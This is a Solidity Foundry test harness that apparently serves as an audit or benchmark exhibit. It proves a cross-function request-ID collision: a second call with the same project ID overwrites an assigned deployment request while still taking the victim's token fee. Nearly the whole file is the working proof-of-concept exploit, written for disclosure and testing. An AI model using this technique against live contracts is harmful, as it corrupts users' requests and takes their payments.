// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment(victim);

        bytes32 pid = keccak256("cross-function-collision");
        string memory proposal = "base64-proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        // Victim creates a deployment request (project is created here).
        vm.prank(victim);
        bytes32 firstReq = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url1);

        // Worker picks up the first request.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, firstReq);

        (, address deployWorkerBefore) = _deploymentStatus(firstReq);
        assertEq(deployWorkerBefore, workerAddress, "worker not assigned before attack");

        // Attack: same projectId/proposal, different serverURL. If the hardcoded
        // index 0 collides, this succeeds and overwrites the first request.
        vm.prank(victim);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid, proposal, address(0), url2, address(mockToken)
            )
        );
        assertTrue(ok, "createAgentWithToken reverted; no cross-function overwrite");

        (, address deployWorkerAfter) = _deploymentStatus(firstReq);
        assertTrue(deployWorkerAfter != workerAddress, "first request was not overwritten");

        assertEq(mockToken.balanceOf(victim), 900, "victim did not pay create-agent fee");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50);
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _deploymentStatus(bytes32 requestID) private view returns (uint8 status, address deployWorker) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status read failed");
        (status, deployWorker) = abi.decode(data, (uint8, address));
    }
}
